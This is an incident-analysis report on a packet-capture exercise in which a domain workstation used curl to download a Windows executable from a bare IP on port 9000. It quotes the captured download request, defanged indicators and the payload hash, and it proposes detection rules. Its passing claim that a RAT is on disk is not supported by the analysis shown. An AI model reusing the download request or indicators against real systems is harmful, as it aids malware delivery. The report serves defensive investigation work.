# Case 02 — EXE pulled by curl from 107.175.82[.]242:9000 to DESKTOP-4VGYQX7

| | |
| --- | --- |
| **Case ID** | 02 |
| **Date analysed** | 2026-12-23 |
| **Evidence source** | pcap (40m 31s, 42,497 packets) |
| **Severity** | High |
| **Verdict** | True positive |
| **Status** | Closed, with open questions |

## 1. Summary

A domain-joined Windows workstation, `DESKTOP-4VGYQX7` (10.10.1.128) on NATUREFORCE.COM, used by the
account `bdiaz`, retrieved a 1.6 MB Windows executable from 107.175.82[.]242:9000 at 19:30:36 UTC.
The request was issued by `curl`, not a browser, so no user clicked a link — something was already
executing on the host and fetched the file on its own. The transfer ran over cleartext HTTP on a
non-standard port, which is how it was recoverable: the executable was extracted from the capture
and hashed. The capture begins three minutes before the download and cannot show how the host came
to run that command, and it does not show the executable being launched. Two earlier retrievals from
`holtandberyl[.]com` are a plausible preceding stage and remain unanalysed.

## 2. Alert

A Windows client on the NATUREFORCE.COM domain retrieved a Windows executable from
107.175.82[.]242:9000. A packet capture of the segment was pulled to identify the host and the file.

| Capture property | Value |
| --- | --- |
| File | 2026-10-01-traffic-analysis-exercise.pcap |
| SHA256 | 287d6dee90cfef71f98a97c42e30444608de2cf59d2f7392a0a6df8dbbc8274b |
| First packet | 2026-10-01 19:27:27 UTC |
| Last packet | 2026-10-01 20:07:58 UTC |
| Duration | 40m 31s |
| Packets | 42,497 |

> `capinfos` and Capture File Properties report local time (+05:30). All times in this report are
> UTC.

## 3. Triage decision

**Verdict: true positive. Severity: high.**

A workstation downloading a file is ordinary; four things together make this one not ordinary:

- **The User-Agent is `curl`, not a browser.** This is the strongest signal. A browser User-Agent
  would mean a person chose to download something — careless, perhaps, but human. `curl` means a
  command ran. Software on the host decided to fetch this, which means software on the host was
  already running that should not have been.
- **The destination is a bare IP address with no domain name.** Legitimate software is distributed
  from named hosts with certificates behind them.
- **Cleartext HTTP on port 9000.** Real vendors serve over HTTPS on 443.
- **The payload is a 1.6 MB executable**, confirmed as a genuine PE binary rather than something
  merely named `.exe`.

Severity is high rather than critical because the evidence stops at delivery: a RAT is on disk, but
this capture does not show it running, and no command-and-control or data movement attributable to
it appears afterwards.

**What a false positive would have looked like:** the same download over HTTPS from a named vendor
host, with a browser or a known updater's User-Agent, during a software deployment window, to a host
whose role explains it. None of those hold.

## 4. Investigation

### Step 1 — Scope the capture

Statistics → Capture File Properties, then Protocol Hierarchy.

| Protocol | Packets | % packets | Bytes | % bytes |
| --- | --- | --- | --- | --- |
| TLS | 10,247 | 24.1% | 30.4 MB | 84.0% |
| HTTP | 32 | 0.1% | 1.66 MB | 4.6% |
| HTTP → Media Type | 1 (reassembled) | — | 1,646,592 | 4.6% |

The HTTP row is the anomaly: 32 packets carrying 1.6 MB. A single reassembled object of that size,
delivered over cleartext HTTP rather than TLS, is where the investigation starts. Active Directory
protocols (Kerberos, LDAP, SMB2, DCE/RPC) confirm this is a domain-joined enterprise segment.

### Step 2 — Identify the host

Statistics → Conversations → IPv4, sorted by bytes. `10.10.1.128` appears in every conversation, so
the capture is of that host's traffic.

| Peer | Packets | Bytes |
| --- | --- | --- |
| 195.63.128.106 | 15,595 | 14 MB |
| 57.150.53.97 | 12,879 | 12 MB |
| 107.175.82.242 | 1,833 | 2 MB |
| 10.10.1.10 | 2,113 | 534 kB |

`10.10.1.10` serves DHCP, DNS (53), LDAP (389) and Kerberos (88) — it is the domain controller.

### Step 3 — Host name, MAC and IP from one packet

**Filter:** `dhcp`

The client's DHCP Request (not the server's ACK) carries all three:

```
Option: (50) Requested IP Address — 10.10.1.128
Client MAC address: Intel_ec:7e:e7 (00:22:fb:ec:7e:e7)
Option: (12) Host Name — DESKTOP-4VGYQX7
```

### Step 4 — User account

**Filter:** `kerberos.CNameString`

Applying CNameString as a column shows the whole authentication sequence at a glance:

| Time (UTC) | Account | Meaning |
| --- | --- | --- |
| 19:27:27 | `desktop-4vgyqx7$` | machine account — the computer joining the domain at boot |
| 19:27:46 | `bdiaz` | user account — the person logging in 19 seconds later |

Realm: `NATUREFORCE.COM`. Accounts ending in `$` are computer accounts, so `bdiaz` is the user.

### Step 5 — The download

**Filter:** `ip.addr == 107.175.82.242`

1,833 packets. Frame 23091 is the request:

```
GET /wilow/runner_ilove.exe HTTP/1.1
Host: 107.175.82.242:9000
User-Agent: curl/8.21.0
Accept: */*
```

The response arrives as roughly 1,170 TCP segments of 1,410 bytes, completing at frame 24916.

**The User-Agent is the finding.** `curl` is a command-line tool, not a browser. Nobody clicked a
link; a command or script issued this request. Whatever ran that command was already executing on
the host before the download, so this is not the first stage of the intrusion.

### Step 6 — Extract and hash the file

File → Export Objects → HTTP → `runner_ilove.exe` → Save, then:

```bash
sha256sum runner_ilove.exe
b789adce70c028a6d17be45ec34667aa95586350ee0c4057e75b138b1ad35061
```

A file's name proves nothing about its contents, so the header was checked as well:

```bash
file runner_ilove.exe
runner_ilove.exe: PE32+ executable for MS Windows 6.00 (GUI), x86-64, 8 sections
```

A genuine 64-bit Windows executable, not merely a file named `.exe`.

The hash is the pivot for threat intelligence. Searching the hash is preferred over uploading the
sample: an upload becomes public, and an attacker monitoring their own sample learns they have been
detected.

### Step 7 — An earlier thread, not followed

Export Objects also lists two small objects from a domain unrelated to Microsoft or the C2:

| Packet | Host | Type | Size | Name |
| --- | --- | --- | --- | --- |
| 8238 | holtandberyl.com | text/html | 178 bytes | prw |
| 8347 | holtandberyl.com | text/html | 178 bytes | crv |

Two 178-byte responses from short, meaningless URIs, retrieved before the executable. This is a
plausible earlier stage of the same chain and is recorded as an open question rather than analysed
here.

## 5. Timeline

All times UTC.

| Time | Event | Evidence |
| --- | --- | --- |
| 19:27:27 | Capture begins; DESKTOP-4VGYQX7 boots and joins the domain | DHCP, Kerberos machine account |
| 19:27:46 | `bdiaz` logs in | Kerberos AS-REQ |
| between 19:27 and 19:30 | Two 178-byte objects retrieved from holtandberyl[.]com | packets 8238, 8347 |
| 19:30:36 | `curl` requests `runner_ilove.exe` from 107.175.82[.]242:9000 | frame 23091 |
| 19:30:36 | 1.6 MB executable transferred | frames 23093–24916 |
| 20:07:58 | Capture ends | capinfos |

The holtandberyl[.]com retrievals are placed by packet number rather than a read timestamp; their
exact times should be confirmed before this timeline is relied on.

## 6. Evidence

| Type | Value | Source |
| --- | --- | --- |
| Host IP | 10.10.1.128 | DHCP Option 50, Conversations |
| MAC | 00:22:fb:ec:7e:e7 (Intel) | DHCP client MAC |
| Host name | DESKTOP-4VGYQX7 | DHCP Option 12 |
| User account | bdiaz | Kerberos cname-string |
| Domain | NATUREFORCE.COM | Kerberos realm |
| Domain controller | 10.10.1.10 | serves DHCP, DNS, LDAP, Kerberos |
| Payload URL | hxxp://107.175.82[.]242:9000/wilow/runner_ilove.exe | HTTP GET, frame 23091 |
| Payload SHA-256 | b789adce70c028a6d17be45ec34667aa95586350ee0c4057e75b138b1ad35061 | sha256sum |
| Payload size and type | 1,646,592 bytes, PE32+ x86-64 | Export Objects, `file` |
| Download tool | curl/8.21.0 | HTTP User-Agent |
| Earlier contact | holtandberyl[.]com | Export Objects, packets 8238 and 8347 |

The sample is kept inside the analysis VM and is not committed to this repository.

## 7. ATT&CK mapping

| Tactic | Technique | ID | Evidence |
| --- | --- | --- | --- |
| Command and Control | Ingress Tool Transfer | T1105 | Executable pulled from an external host |
| Command and Control | Application Layer Protocol: Web Protocols | T1071.001 | HTTP GET |
| Command and Control | Non-Standard Port | T1571 | HTTP served on TCP 9000 |
| Execution | Command and Scripting Interpreter | T1059 | curl invoked by something already running on the host |

## 8. Impact

What the evidence supports:

- A 1.6 MB Windows executable reached `DESKTOP-4VGYQX7` from an attacker-controlled host and
  completed its transfer.
- Something on the host was already running code of the attacker's choosing before the download:
  `curl` does not launch itself. The compromise therefore predates the event that raised the alert.
- The download ran in the context of a logged-in domain user, `bdiaz`, whose credentials and access
  must now be treated as exposed.

What the evidence does not support, and should not be claimed:

- **Whether the executable ran.** The capture shows the file arriving, not the process starting.
  That question is answerable only from the host's own logs and memory.
- **How the host was first compromised.** The capture begins at 19:27:27 and the download is at
  19:30:36; whatever came first is outside this window.
- **Whether data left the network.** TLS carries 84% of the bytes in this capture and cannot be
  read, so command-and-control or exfiltration inside that traffic would not be visible here.

## 9. Containment and remediation

| Action | Why | Priority |
| --- | --- | --- |
| Isolate 10.10.1.128 from the network | Unknown code is on the host and something is already executing | Immediate |
| Capture memory and disk images before any reboot | Execution and initial access are only recoverable from the host | Immediate |
| Reset `bdiaz` credentials and invalidate Kerberos tickets | The download ran under that account's context | Immediate |
| Block 107.175.82[.]242 and holtandberyl[.]com at the perimeter, and log hits | Stops retrieval and reveals any other affected host | Immediate |
| Hunt the estate for the SHA-256, the URL, and `curl` User-Agents from workstations | Find other victims of the same delivery | Short term |
| Review the proxy and DNS logs for 10.10.1.128 before 19:27 | The initial access is outside the capture but may be in the logs | Short term |
| Review what `bdiaz` could reach | Scope the possible exposure | Short term |

## 10. Detection gap

**What fired:** a signature on traffic to the known-bad address. It worked, but it depends on
already knowing that address — it would have been silent against infrastructure first seen today.

**The behaviour worth detecting instead** is an executable arriving over cleartext HTTP from a host
with no domain name. That pattern holds whatever IP the attacker moves to:

1. An HTTP response carrying a PE file (`MZ` header or `application/octet-stream` with a `.exe`
   URI), on any port, where the request was not TLS.
2. A `Host` header that is a bare IP address rather than a domain name.
3. A `curl` or `wget` User-Agent from a workstation, which has no routine reason to use either.

Rule 1 is the one to write first: it catches the delivery itself rather than a property of this
particular attacker. Expected false positives are software updaters and internal deployment tooling
that still use plain HTTP, and some embedded or IoT devices — all of which can be excluded by asset
group rather than by weakening the rule.

`sigma-rules/exe-over-cleartext-http.yml` — to be written and tested against this pcap.

## 11. Lessons learned

- Comparing **% packets against % bytes** in Protocol Hierarchy found the anomaly in seconds. HTTP
  was 0.1% of packets but 4.6% of bytes; that mismatch is what a large file transfer looks like, and
  it pointed at the right 32 packets out of 42,497.
- **Apply as Column** on `kerberos.CNameString` turned 33 packets into a readable login sequence —
  machine account at boot, user account 19 seconds later — instead of expanding one packet at a
  time.
- **The User-Agent said more about the intrusion than the file name did.** `runner_ilove.exe` is
  just a name; `curl/8.21.0` is the fact that reframes the whole case, because it means the
  compromise started before anything in this capture.
- Identifying `10.10.1.10` as the domain controller came from the ports it served, not from being
  told. Case 01's exercise named the DC; this one did not.

**Open questions**

1. How the host came to run `curl` — no evidence of the preceding stage in this capture.
2. What `holtandberyl[.]com` served, and whether it is part of the same chain.
3. Whether the executable ran; the capture shows the transfer, not the execution.

*Published exercise answers were not consulted before this report was written.*
